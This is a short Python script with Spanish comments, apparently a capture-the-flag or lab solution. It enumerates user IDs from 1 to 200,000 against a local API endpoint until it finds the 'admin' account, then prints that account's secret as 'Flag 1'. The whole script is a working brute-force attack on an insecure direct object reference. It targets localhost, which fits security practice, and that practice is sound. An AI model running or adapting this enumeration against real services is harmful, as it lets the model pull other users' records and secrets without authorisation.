import urllib.request
import json
import time
import sys

# Iniciar el timer
start_time = time.time()
print("Iniciando fuerza bruta para encontrar al usuario 'admin'...")
print("Esto puede tardar unos minutos. Por favor espera...\n")

# El ID sabemos que está por debajo de 200,000
for i in range(1, 200000):
    url = f"http://localhost:3000/api/users?id={i}"
    try:
        # Realizamos la petición HTTP
        with urllib.request.urlopen(url) as response:
            data = json.loads(response.read().decode())
            # Si el usuario es "admin", nos detenemos
            if data and data[0].get("name") == "admin":
                elapsed_time = time.time() - start_time
                print("\n" + "="*50)
                print("¡Usuario Encontrado!")
                print(f"ID: {i}")
                print(f"Secreto (Bandera 1): {data[0].get('secret')}")
                print(f"Tiempo real transcurrido: {elapsed_time:.2f} segundos")
                print("="*50)
                break
    except urllib.error.HTTPError as e:
        # El servidor retorna 404 si el usuario no existe, ignoramos y seguimos
        pass
    except Exception as e:
        print(f"Error inesperado: {e}")
        break

    # Imprimir progreso cada 5,000 intentos para no saturar la consola pero mostrar actividad
    if i % 5000 == 0:
        sys.stdout.write(f"\rProgreso: {i} IDs verificados... ({time.time() - start_time:.2f} s)")
        sys.stdout.flush()
